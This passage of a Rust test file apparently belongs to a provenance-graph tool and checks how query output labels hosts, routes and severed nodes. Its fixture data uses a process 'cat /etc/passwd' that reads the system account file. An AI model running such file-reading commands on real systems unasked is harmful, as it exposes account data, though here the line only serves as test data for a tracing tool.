        EntityRef::new(EntityId(0x32), NodeKind::Process),
    );
    let g = b.freeze(Fidelity::unqualified());
    let from = g.node_by_entity(EntityId(0x30)).unwrap();
    let budgets = aetia_query::Budgets::default();
    let sg = aetia_query::descendants(&g, from, aetia_model::Timestamp(0), budgets);
    let kind = QueryKind::Descendants;
    let out = aetia_cli::render::text::render_text_subgraph(&g, &sg, kind, "x", 1);
    let line = out
        .lines()
        .find(|l| l.contains("Process 7 "))
        .expect("drawn");
    let (what, _) = line.split_once(" [").unwrap_or((line, ""));
    assert!(what.ends_with(" on unknown host"), "{out}");
}

#[test]
fn a_severed_node_of_a_route_answer_says_its_host() {
    use aetia_model::{Attribution, EntityId, Fidelity, Severed};
    let mut b = aetia_fixtures::two_hosts_builder();
    b.note_drop(
        &[Attribution {
            entity: EntityId(0x22),
            severed: Severed::Outbound,
        }],
        "lost",
    );
    let out = route_text(&b.freeze(Fidelity::unqualified()), 0x21, 0x23);
    assert!(
        out.contains("  severed: Process 100 cat /etc/passwd on alpha (lost)\n"),
        "{out}"
    );
}

#[test]
fn a_route_marks_only_the_hops_off_the_host_it_starts_on() {
    use aetia_model::{EntityId, EntityRef, Fidelity, NodeKind};
    let mut b = aetia_fixtures::two_hosts_builder();
    read_on(
        &mut b,
        4_000,
        0x23,
        EntityRef::new(EntityId(0x25), NodeKind::Process),
    );
    let out = route_text(&b.freeze(Fidelity::unqualified()), 0x21, 0x25);
    let hops: Vec<&str> = out
        .lines()
        .skip_while(|l| !l.is_empty())
        .map(str::trim_start)
        .filter(|l| !l.is_empty() && !l.starts_with("+-"))
        .collect();
    assert_eq!(
        hops,
        [
            "File /etc/passwd",
            "Process 100 cat /etc/passwd",
            "File /tmp/alpha-only",
            "Process 100 cat /etc/passwd on beta",
        ],
        "{out}"
    );
}

#[test]
fn a_drawn_route_says_the_host_of_each_node() {
    let path = snapshot("two-hosts");
    let (from, to) = ("/etc/passwd", "/tmp/alpha-only");
    let out = run_path_query(&path, from, to, None, "0", Format::Dot, false, false)
        .unwrap()
        .0;
    assert!(
        out.contains(r#"[label="File /etc/passwd\non alpha""#),
        "{out}"
    );
    assert!(
        out.contains(r#"[label="File /tmp/alpha-only\non alpha""#),
        "{out}"
    );
}

#[test]
fn a_snapshot_of_one_host_prints_no_host() {
    use aetia_model::{
        Attribution, EdgeKind, EntityId, EntityRef, Event, Fidelity, NodeKind, Severed, Timestamp,
    };
    let build = |host: Option<&str>| {
        let end = |id, kind, path: &str| {
            let mut r = EntityRef::new(EntityId(id), kind);
            r.attrs.path = Some(path.into());
            r.attrs.host = host.map(Into::into);
            r
        };
        let file = |id, path| end(id, NodeKind::File, path);
        let tool = || end(2, NodeKind::Process, "/bin/tool");
        let mut b = aetia_graph::GraphBuilder::new("test", "0.1.0");
        for (ts, kind, src, dst) in [
            (1_000, EdgeKind::Read, file(1, "/in"), tool()),
            (2_000, EdgeKind::Write, tool(), file(3, "/out")),
        ] {
            b.push(Event {
                ts: Timestamp(ts),
                kind,
                src,
                dst,
                source_offset: ts as u64,
            });
        }
        // So that the route answer lists a severed node too.
        b.note_drop(
            &[Attribution {
                entity: EntityId(2),
                severed: Severed::Outbound,
            }],
            "lost",
        );
        b.freeze(Fidelity::unqualified())
    };
    let closure = |g: &aetia_graph::Graph| {
        let from = g.node_by_entity(EntityId(1)).unwrap();
        let budgets = aetia_query::Budgets::default();
        let sg = aetia_query::descendants(g, from, Timestamp(0), budgets);
        aetia_cli::render::text::render_text_subgraph(g, &sg, QueryKind::Descendants, "/in", 1)
    };
    let (one, none) = (build(Some("solo")), build(None));
    assert_eq!(closure(&one), closure(&none));
    let route = route_text(&one, 1, 3);
    assert!(route.contains("  severed: "), "{route}");
    assert_eq!(route, route_text(&none, 1, 3));

    let dir = std::env::temp_dir().join(format!("aetia-cli-one-host-{}", std::process::id()));
    std::fs::create_dir_all(&dir).unwrap();
    let file = dir.join("one-host.aetia");
    one.write_snapshot(&file).unwrap();
    let out = aetia_cli::inspect(&file, false, aetia_cli::InspectFormat::Text).unwrap();
    assert!(out.contains("hosts: 1 (solo: 3 nodes)\n"), "{out}");
}
